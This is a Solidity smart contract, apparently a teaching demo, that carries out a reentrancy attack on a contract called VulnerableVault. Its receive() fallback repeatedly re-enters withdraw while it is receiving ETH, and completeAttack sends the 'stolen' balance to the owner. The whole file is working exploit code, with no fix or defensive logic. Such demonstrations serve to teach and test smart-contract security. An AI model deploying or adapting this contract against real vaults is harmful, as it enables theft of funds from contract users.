// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVulnerableVault {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function getBalance(address user) external view returns (uint256);
}

/**
 * @title ReentrancyAttack
 * @notice Contract that exploits the reentrancy vulnerability in VulnerableVault
 * @dev This contract demonstrates how the reentrancy attack works
 */
contract ReentrancyAttack {
    IVulnerableVault public vault;
    address public owner;
    uint256 public attackCount;
    uint256 public totalStolen;
    
    event AttackStarted(address indexed attacker, uint256 amount);
    event AttackCompleted(address indexed attacker, uint256 stolenAmount);
    event ReentrancyDetected(uint256 count);
    
    constructor(address _vaultAddress) {
        vault = IVulnerableVault(_vaultAddress);
        owner = msg.sender;
    }
    
    // Fallback function that gets called when ETH is received
    receive() external payable {
        if (msg.sender == address(vault) && attackCount < 10) {
            attackCount++;
            emit ReentrancyDetected(attackCount);
            
            // Continue the attack by withdrawing more funds
            uint256 vaultBalance = vault.getBalance(address(this));
            if (vaultBalance > 0) {
                vault.withdraw(vaultBalance);
            }
        }
    }
    
    // Start the reentrancy attack
    function startAttack() external payable {
        require(msg.sender == owner, "Only owner can start attack");
        require(msg.value > 0, "Need ETH to deposit");
        
        // Deposit ETH to establish a balance
        vault.deposit{value: msg.value}();
        
        emit AttackStarted(msg.sender, msg.value);
        
        // Start the attack by withdrawing
        vault.withdraw(msg.value);
    }
    
    // Complete the attack and collect funds
    function completeAttack() external {
        require(msg.sender == owner, "Only owner can complete attack");
        
        uint256 balance = address(this).balance;
        totalStolen += balance;
        
        // Send stolen funds to owner
        (bool success, ) = owner.call{value: balance}("");
        require(success, "Transfer failed");
        
        emit AttackCompleted(owner, balance);
        
        // Reset for next attack
        attackCount = 0;
    }
    
    function getContractBalance() external view returns (uint256) {
        return address(this).balance;
    }
    
    function getVaultBalance() external view returns (uint256) {
        return vault.getBalance(address(this));
    }
}